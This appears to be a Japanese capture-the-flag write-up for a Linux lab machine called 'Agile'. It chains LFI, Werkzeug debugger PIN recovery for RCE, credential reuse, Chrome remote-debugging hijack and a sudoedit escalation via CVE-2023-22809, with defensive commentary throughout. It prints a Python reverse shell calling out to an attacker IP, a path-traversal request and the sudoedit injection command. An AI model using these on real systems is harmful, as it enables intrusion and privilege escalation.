# Agile

| | |
|---|---|
| OS | Linux (Ubuntu 22.04) |
| Difficulty | Medium |
| 攻略日 | 2026-06 |
| 主要テクニック | LFI / Werkzeug デバッガ PIN 算出による RCE / DB経由の横移動 / Chrome リモートデバッグ / CVE-2023-22809 (sudoedit) による権限昇格 |

> 注記: このマシンのメモにはDB上の認証情報・パスワードハッシュ・vault内容が多数含まれるため、スクリーンショットは割愛し、認証情報はすべて伏せています（`<REDACTED>`）。
> 注記: メモは攻略当時の思考ログを再構成したものです。最終的な root シェル取得の画面キャプチャはメモに残っていないため、権限昇格は「手順と原理」までを記載しています。

## Summary

`superpass.htb` はFlask製のパスワードマネージャWebアプリ。ファイルダウンロード機能に LFI があり、`/etc/passwd` やアプリ内部ファイルを読める。Werkzeug デバッガのPIN算出に必要な情報をLFIで集めてデバッグコンソールからRCE（www-data）。設定ファイルからDB認証情報を得て、vaultに保存された corum のパスワードで SSH。テスト環境のChromeリモートデバッグ経由で edwards の認証情報を取得して横移動。最後に edwards の `sudoedit` 権限と CVE-2023-22809 を悪用し、root がsourceする `activate` を書き換えて権限昇格する。

## Recon

### nmap / Web

nginx 1.18.0 の背後に `superpass.htb`（パスワード生成・保管サービス）。エラー時のトレースバックに Werkzeug が出るため、Flask (python3.10) + MySQL 構成と判断。リンクに `/vault`、`/account/login`、`/download` 等。

> 補足: エラーページに出る `werkzeug` はFlaskの標準WSGI。これだけで「Flask製」「Pythonのバージョン」「デバッグモードの有無」を推測できる。スタックトレースはフレームワーク・パス・依存ライブラリの宝庫で、攻撃の設計図になる。

## Foothold

### LFI (ファイルダウンロード機能)

ユーザ登録後に使える `/download?fn=` が、`/tmp` 配下のファイルをそのまま返す。

```
/download?fn=../etc/passwd
```

`../etc/passwd` でパストラバーサルが成立し、任意ファイルを読める。シェルを持つユーザを列挙:

```
corum:x:1000:1000:...:/home/corum:/bin/bash
runner:x:1001:1001::/app/app-testing/:/bin/sh
edwards:x:1002:1002::/home/edwards:/bin/bash
dev_admin:x:1003:1003::/home/dev_admin:/bin/bash
```

> 補足: `fn` に渡した値がそのまま `/tmp/<fn>` としてファイルパスに連結されていた。入力をパスの一部に使う実装は、`../` の正規化・ホワイトリスト化をしないと即パストラバーサルになる。

### Werkzeug デバッガ PIN 算出 → RCE

アプリがデバッグモードで動いており、例外発生時に Werkzeug の対話型デバッガが開く。コンソールはPINで保護されているが、PINは**算出可能な固定情報**から生成される。必要な材料をLFIで収集する。

- ユーザ名（アプリ実行ユーザ）
- modname: `flask.app` / appの `__file__`: `/app/venv/lib/python3.10/site-packages/flask/app.py`
- MACアドレス: `/sys/class/net/eth0/address` → 10進数化
- machine-id: `/etc/machine-id`、`/proc/sys/kernel/random/boot_id`
- cgroup: `/proc/self/cgroup` → `superpass.service`

これらからPINを再現してデバッグコンソールに入り、任意Pythonを実行（RCE）。リバースシェルを取得し www-data を得る。

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.16.4",1234))
os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2)
import pty;pty.spawn("/bin/bash")
```

> 補足: Werkzeug のデバッガPINは「サーバ固有だが取得可能な値」（machine-id, MAC, モジュールパス等）のハッシュで決まる。LFIでこれらを全部読めると、公開アルゴリズムでPINを再計算できてしまう。「デバッグモードを本番で有効にしない」が対策。LFIとデバッガの合わせ技は典型的なFlask攻撃チェーン。

### DB 認証情報 → 横移動 (corum)

www-data で設定ファイルを確認。

```
/app/config_prod.json
  "SQL_URI": "mysql+pymysql://superpassuser:<REDACTED>@localhost/superpass"
```

MySQL に接続し、`passwords` テーブル（各ユーザがvaultに保存したパスワード）と `users` テーブル（ログインハッシュ）を確認。corum が "agile" サイト用に保存していたパスワードがそのまま corum のSSHパスワードになっており、SSHでログイン成功。

```
mysql -u superpassuser -p superpass
> select * from passwords;   # url=agile, username=corum, password=<REDACTED>
$ ssh corum@agile
```

> 補足: パスワードマネージャに保存された「他サービス用パスワード」が、本人のシステムログイン情報を兼ねていた。人はパスワードを使い回すという前提が横移動の鍵。vault/DBを取れたら、そこに入っている資格情報を別の認証面に当ててみる。

### Chrome リモートデバッグ → 横移動 (edwards)

テスト環境 `test.superpass.htb` がローカルの `localhost:41829` でデバッグポートを開いた Chromium 上で動作している。SSHポートフォワード経由で `chrome://inspect`（リモートターゲット 127.0.0.1:41829）から対象ブラウザにアタッチし、保持されたセッション／vault から edwards の認証情報を取得。edwards で SSH。

```
$ ssh edwards@agile   # password: <REDACTED>
```

> 補足: `--remote-debugging-port` 付きで起動した Chrome/Chromium は、そのポートに接続した任意クライアントからページ操作・Cookie・保存値を読める。ポートフォワードで手元の `chrome://inspect` から繋ぎ、ログイン済みのブラウザ状態を乗っ取る発想。デバッグポートの放置は強力な横移動経路になる。

## Privilege Escalation

### sudo 権限の確認

```
$ sudo -l   # as edwards
User edwards may run the following commands on agile:
    (dev_admin) sudoedit /app/config_test.json
    (dev_admin) sudoedit /app/app-testing/tests/functional/creds.txt
```

edwards は `dev_admin` として特定ファイルを `sudoedit` できる。

### CVE-2023-22809 (sudoedit 引数インジェクション)

`sudoedit` は `EDITOR`/`SUDO_EDITOR` 環境変数のエディタ指定を信頼する。CVE-2023-22809 は、エディタ指定に `--` を混ぜることで、許可されていない**追加ファイル**を編集対象に差し込めるバグ。

```
EDITOR='vim -- /app/venv/bin/activate' sudoedit -u dev_admin /app/config_test.json
```

これで本来許可されていない `/app/venv/bin/activate` を dev_admin 権限で編集できる。

> 補足: `sudoedit file` は「このファイルだけ編集可」という制限のはずが、`EDITOR='vim -- 別ファイル'` と書くと `--` 以降が追加の引数ファイルとして展開され、制限外のファイルも開けてしまう。許可リストを `--` で素通りさせるのが本質。

### root への昇格（原理）

`/etc/bash.bashrc` が `/app/venv/bin/activate` を source している。root が走らせる処理（`/app/test_and_update.sh` が pytest 経由で動くのを pspy で UID=0 として確認）がbashを起動する際にこの `activate` が読み込まれる。よって上の手法で `activate` に悪意あるコマンドを書き込めば、root のタイミングで実行され権限昇格に至る。

> 補足: 「書き込めるファイル」×「上位権限が読み込む／実行するファイル」の交差点を探すのが権限昇格の定石。ここでは CVE で得た `activate` への書き込み権と、root が間接的にそれをsourceする事実が噛み合っている。

user flag: `<REDACTED>`
root flag: `<REDACTED>`

## Lessons Learned

- スタックトレースはフレームワーク・パス・依存を露出させる。Flaskなら Werkzeug デバッガ＋LFIでPINを再現しRCEに繋がる定番ルート。
- パスワードマネージャ/DBを取れたら、中の資格情報を別の認証面（SSH等）に当てる。使い回しは横移動の主要導線。
- `--remote-debugging-port` を開いた Chrome はセッションごと乗っ取れる。デバッグ機能の本番放置は危険。
- `sudo -l` の `sudoedit` は CVE-2023-22809 を疑う。`EDITOR='... -- 対象'` で許可外ファイルを編集できる。
- 権限昇格は「自分が書けるファイル」と「rootが読む/実行するファイル」の交差を探す。
